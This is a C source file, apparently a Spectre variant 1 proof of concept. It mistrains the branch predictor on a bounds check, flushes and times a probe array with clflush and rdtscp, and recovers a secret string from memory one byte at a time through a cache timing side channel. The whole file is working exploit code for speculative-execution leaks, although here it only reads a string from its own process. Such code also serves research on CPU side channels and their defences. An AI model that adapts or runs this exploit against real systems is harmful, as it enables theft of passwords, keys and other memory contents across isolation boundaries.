#include <stdio.h>
#include <stdint.h>
#include <x86intrin.h>
#include <string.h>

#define CACHE_LINE_SIZE 512
#define TRAIN_LOOP 30
#define ATTEMPT_LOOP 1000
#define THRESHOLD 80

unsigned int arr_limit = 16;
uint8_t arr[160] = {1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16};
char secret[] = "The Magic Words are SqueamishOssifrage.";
uint8_t channel[256 * CACHE_LINE_SIZE];
volatile uint8_t prevent_opt = 0;

void victim_func(size_t idx) {
    if (idx < arr_limit) {
        prevent_opt &= channel[arr[idx] * CACHE_LINE_SIZE];
    }
}

void flush_side_channel() {
    for (int i = 0; i < 256; i++) {
        _mm_clflush(&channel[i * CACHE_LINE_SIZE]);
    }
    _mm_clflush(&arr_limit);
}

void spectre_leak(size_t malicious_idx, uint8_t *leak, int *hit_score) {
    int timing[256] = {0};
    int temp = 0;
    for (int tries = ATTEMPT_LOOP; tries > 0; tries--) {
        flush_side_channel();
        size_t train_idx = tries % arr_limit;
        for (int j = TRAIN_LOOP - 1; j >= 0; j--) {
            _mm_clflush(&arr_limit);
            for (volatile int z = 0; z < 100; z++) {}
            size_t x = ((j % 6) - 1) & ~0xFFFF;
            x = (x | (x >> 16));
            x = train_idx ^ (x & (malicious_idx ^ train_idx));
            victim_func(x);
        }
        for (int i = 0; i < 256; i++) {
            int mix = (i * 149 + 37) & 255;
            volatile uint8_t *addr = &channel[mix * CACHE_LINE_SIZE];
            uint64_t t1 = __rdtscp(&temp);
            prevent_opt = *addr;
            uint64_t t2 = __rdtscp(&temp) - t1;
            if (t2 <= THRESHOLD && mix != arr[tries % arr_limit]) {
                timing[mix]++;
            }
        }
    }
    int best = 0;
    for (int i = 1; i < 256; i++) {
        if (timing[i] > timing[best]) best = i;
    }
    *leak = (uint8_t)best;
    *hit_score = timing[best];
}

int main() {
    for (int i = 0; i < sizeof(channel); i++) channel[i] = 1;
    size_t offset = (size_t)(secret - (char *)arr);
    int secret_len = strlen(secret);
    printf("[Spectre PoC] Secret extraction begins!\n");
    for (int i = 0; i < secret_len; i++) {
        uint8_t value;
        int score;
        spectre_leak(offset + i, &value, &score);
        printf("Leak[%02d]: 0x%02x ('%c') | score=%d\n", i, value, (value >= 32 && value <= 126) ? value : '?', score);
        fflush(stdout);
    }
    return 0;
}
